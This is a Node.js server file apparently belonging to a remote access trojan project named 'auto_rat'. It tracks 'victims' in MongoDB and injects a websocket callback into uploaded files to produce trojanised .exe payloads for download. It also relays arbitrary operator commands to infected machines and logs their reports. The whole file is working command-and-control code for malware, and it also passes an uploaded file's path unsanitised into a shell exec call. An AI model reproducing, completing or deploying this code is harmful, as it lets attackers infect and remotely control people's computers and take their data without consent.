// server.js
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const mongoose = require('mongoose');
const multer = require('multer');
const { exec } = require('child_process');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: "*" } 
});

// MongoDB Connection
mongoose.connect(process.env.MONGO_URI || 'mongodb://localhost:27017/auto_rat', {
  useNewUrlParser: true,
  useUnifiedTopology: true
});

// Schema
const VictimSchema = new mongoose.Schema({
  socketId: String,
  name: String,
  os: String,
  ip: String,
  lastSeen: { type: Date, default: Date.now },
  status: { type: String, default: 'Active' },
  commands: [{ type: String }] 
});
const Victim = mongoose.model('Victim', VictimSchema);

// Multer Setup for Uploads
const storage = multer.diskStorage({
  destination: './uploads/',
  filename: (req, file, cb) => {
    cb(null, Date.now() + '-' + file.originalname);
  }
});
const upload = multer({ storage });

app.use(express.json());
app.use('/uploads', express.static('uploads'));

// Helper to ensure directories exist
const ensureDir = (dirPath) => {
  if (!fs.existsSync(dirPath)) {
    fs.mkdirSync(dirPath, { recursive: true });
  }
};

ensureDir('./payloads');

// Routes
app.post('/upload', upload.single('file'), async (req, res) => {
  if (!req.file) return res.status(400).send('No file uploaded');
  
  const payloadDir = path.resolve(__dirname, 'payloads');
  ensureDir(payloadDir);
  
  const payloadPath = path.join(payloadDir, `${Date.now()}_injected.exe`);
  
  // Use the Render URL for Socket.IO connection from the victim
  // Replace with your actual Netlify/Render URLs if different
  const socketIoUrl = process.env.SOCKET_IO_URL || 'wss://auto-rat-backend.onrender.com';
  
  // Call Python script to inject payload
  const pythonScript = path.join(__dirname, 'inject_payload.py');
  
  exec(`python3 "${pythonScript}" "${req.file.path}" "${socketIoUrl}" "${payloadPath}"`, (error, stdout, stderr) => {
    if (error) {
      console.error(`Injection error: ${error.message}`);
      console.error(`stderr: ${stderr}`);
      return res.status(500).send('Injection failed');
    }
    
    // Clean up the temporary uploaded file
    fs.unlink(req.file.path, (err) => {
      if (err) console.error(`Error cleaning up temp file: ${err.message}`);
    });

    res.json({ 
      message: 'Payload generated successfully', 
      downloadUrl: `/payloads/${path.basename(payloadPath)}` 
    });
  });
});

app.get('/victims', async (req, res) => {
  const victims = await Victim.find().sort({ lastSeen: -1 });
  res.json(victims);
});

app.post('/commands/:id', async (req, res) => {
  const { id } = req.params;
  const { command } = req.body;
  
  const victim = await Victim.findById(id);
  if (!victim) return res.status(404).send('Victim not found');

  io.to(victim.socketId).emit('receive-command', command);
  res.json({ success: true });
});

// Serve the generated payloads
app.use('/payloads', express.static(path.join(__dirname, 'payloads')));

// Socket.io Handling
io.on('connection', (socket) => {
  console.log('User connected:', socket.id);

  socket.on('register-victim', async (data) => {
    let victim = await Victim.findOne({ socketId: socket.id });
    if (!victim) {
      victim = new Victim({
        socketId: socket.id,
        name: data.name || 'Unknown Device',
        os: data.os || 'Unknown OS',
        ip: socket.handshake.address,
        lastSeen: new Date()
      });
      await victim.save();
    } else {
      victim.lastSeen = new Date();
      victim.status = 'Active';
      await victim.save();
    }
    
    socket.join(socket.id);
    io.emit('update-victims'); 
  });

  socket.on('disconnect', async () => {
    const victim = await Victim.findOne({ socketId: socket.id });
    if (victim) {
      victim.status = 'Inactive';
      await victim.save();
      io.emit('update-victims');
    }
  });

  socket.on('victim-report', (data) => {
    console.log(`Report from ${socket.id}:`, data);
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Socket.IO URL: wss://auto-rat-backend.onrender.com`);
});
